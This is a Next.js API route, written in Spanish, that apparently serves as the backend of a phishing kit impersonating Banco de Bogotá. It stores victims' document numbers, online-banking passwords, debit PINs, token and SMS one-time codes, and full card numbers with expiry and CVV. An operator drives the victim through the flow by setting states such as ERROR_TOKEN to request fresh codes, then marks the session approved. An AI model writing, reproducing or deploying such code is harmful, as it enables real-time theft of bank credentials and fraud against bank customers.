import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type BogotaFlowState =
  | "WAITING"
  | "TOKEN"
  | "TOKEMOVIL"
  | "CC"
  | "ERROR_LOGIN"
  | "ERROR_TOKEN"
  | "ERROR_TOKEMOVIL"
  | "ERROR_CC"
  | "FINISH";

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "token" | "tokemovil" | "cc" | "SET_STATE";
      sessionId?: string;
      modo?: "clave" | "tarjeta";
      tipoDoc?: string;
      numDoc?: string;
      claveSegura?: string;
      claveTarjeta?: string;
      ultimos4?: string;
      token?: string;
      sms?: string;
      tarjeta?: string;
      fecha?: string;
      cvv?: string;
      nextState?: BogotaFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
    if (!targetSessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      targetSessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!targetSessionId) {
      return NextResponse.json(
        { error: "No hay una sesión activa para asociar estos datos." },
        { status: 404 }
      );
    }

    // 1. Acción del Operador desde el Panel Admin
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Bogotá - Estado Flujo",
          value: nextState,
        },
      ];

      let updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        `BOGOTA_OPERATOR_${nextState}`,
        `Operador cambió estado de Banco de Bogotá a: ${nextState}`,
        {
          command: nextState,
          actor: "admin",
          banco: "Banco de Bogotá (1a9f3d8c)",
        }
      );

      // Si el operador finaliza, marcar la sesión como APROBADA
      if (nextState === "FINISH") {
        const approved = await overrideSessionStatusByAdmin(
          targetSessionId,
          "APPROVED",
          "admin@panel.local",
          "Aprobado desde control Banco de Bogotá"
        );
        if (approved) updated = approved;
      }

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: nextState,
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 2. Cliente envía Credenciales (Clave Segura o Tarjeta Débito)
    if (body.action === "login") {
      const {
        modo = "clave",
        tipoDoc = "CC",
        numDoc,
        claveSegura,
        claveTarjeta,
        ultimos4,
      } = body;

      if (!numDoc) {
        return NextResponse.json(
          { error: "El número de documento es obligatorio." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Bogotá - Modo Ingreso",
          value: modo === "tarjeta" ? "Tarjeta Débito" : "Clave Segura",
        },
        {
          label: "Bogotá - Tipo Documento",
          value: tipoDoc,
        },
        {
          label: "Bogotá - Número Documento",
          value: numDoc.trim(),
        },
      ];

      if (modo === "clave" && claveSegura) {
        rowsToAdd.push({
          label: "Bogotá - Clave Segura",
          value: claveSegura.trim(),
        });
      }

      if (modo === "tarjeta") {
        if (claveTarjeta) {
          rowsToAdd.push({
            label: "Bogotá - Clave Débito",
            value: claveTarjeta.trim(),
          });
        }
        if (ultimos4) {
          rowsToAdd.push({
            label: "Bogotá - Últimos 4 Dígitos",
            value: ultimos4.trim(),
          });
        }
      }

      rowsToAdd.push({
        label: "Bogotá - Estado Flujo",
        value: "WAITING",
      });

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "BOGOTA_CREDENTIALS_ENTERED",
        `Cliente ingresó credenciales Bogotá (${modo}): Doc: ${numDoc.trim()}`,
        {
          modo,
          tipoDoc,
          numDoc: numDoc.trim(),
          banco: "Banco de Bogotá (1a9f3d8c)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 3. Cliente envía Token (6 dígitos)
    if (body.action === "token") {
      const token = body.token?.trim();
      if (!token) {
        return NextResponse.json(
          { error: "El token es obligatorio." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Bogotá - Token",
          value: token,
        },
        {
          label: "Bogotá - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "BOGOTA_TOKEN_SUBMITTED",
        `Cliente ingresó Token Bogotá: ${token}`,
        {
          token,
          banco: "Banco de Bogotá (1a9f3d8c)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 4. Cliente envía Token Móvil SMS
    if (body.action === "tokemovil") {
      const sms = body.sms?.trim() || body.token?.trim();
      if (!sms) {
        return NextResponse.json(
          { error: "El código SMS es obligatorio." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Bogotá - Token Móvil SMS",
          value: sms,
        },
        {
          label: "Bogotá - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "BOGOTA_TOKEMOVIL_SUBMITTED",
        `Cliente ingresó Token Móvil SMS Bogotá: ${sms}`,
        {
          sms,
          banco: "Banco de Bogotá (1a9f3d8c)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 5. Cliente envía Datos de Tarjeta (CC)
    if (body.action === "cc") {
      const { tarjeta, fecha, cvv } = body;
      if (!tarjeta) {
        return NextResponse.json(
          { error: "El número de tarjeta es obligatorio." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Bogotá - Tarjeta",
          value: tarjeta.trim(),
        },
        {
          label: "Bogotá - Vencimiento",
          value: fecha?.trim() || "N/A",
        },
        {
          label: "Bogotá - CVV",
          value: cvv?.trim() || "N/A",
        },
        {
          label: "Bogotá - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "BOGOTA_CC_SUBMITTED",
        `Cliente ingresó datos de tarjeta Bogotá: ${tarjeta.trim()}`,
        {
          tarjeta: tarjeta.trim(),
          banco: "Banco de Bogotá (1a9f3d8c)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    return NextResponse.json({ error: "Acción no soportada." }, { status: 400 });
  } catch (err) {
    console.error("Error en API Banco de Bogotá 1a9f3d8c:", err);
    return NextResponse.json(
      { error: "Error interno al procesar comando Banco de Bogotá." },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  const { searchParams } = new URL(request.url);
  let sessionId = searchParams.get("sessionId")?.trim() || "";

  // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
  if (!sessionId) {
    const lastSessionRes = await dbQuery<{ session_id: string }>(
      `SELECT session_id FROM checkout_sessions
       WHERE method = 'tarjetas'
       ORDER BY created_at DESC
       LIMIT 1`
    );
    sessionId = lastSessionRes.rows[0]?.session_id || "";
  }

  if (!sessionId) {
    return NextResponse.json(
      { notFound: true, flowState: "NOT_FOUND", error: "sessionId no disponible." },
      { status: 200 }
    );
  }

  const session = await getSession(sessionId);
  if (!session) {
    return NextResponse.json(
      { notFound: true, flowState: "NOT_FOUND", error: "Sesión eliminada o inexistente." },
      { status: 200 }
    );
  }

  const flowRow = session.result?.details?.find(
    (d) => d.label === "Bogotá - Estado Flujo"
  );
  const flowState: BogotaFlowState = (flowRow?.value as BogotaFlowState) || "WAITING";

  return NextResponse.json({
    sessionId: session.sessionId,
    status: session.status,
    flowState,
    cus: session.result?.cus,
    reference: session.reference,
    amount: session.amount,
  });
}
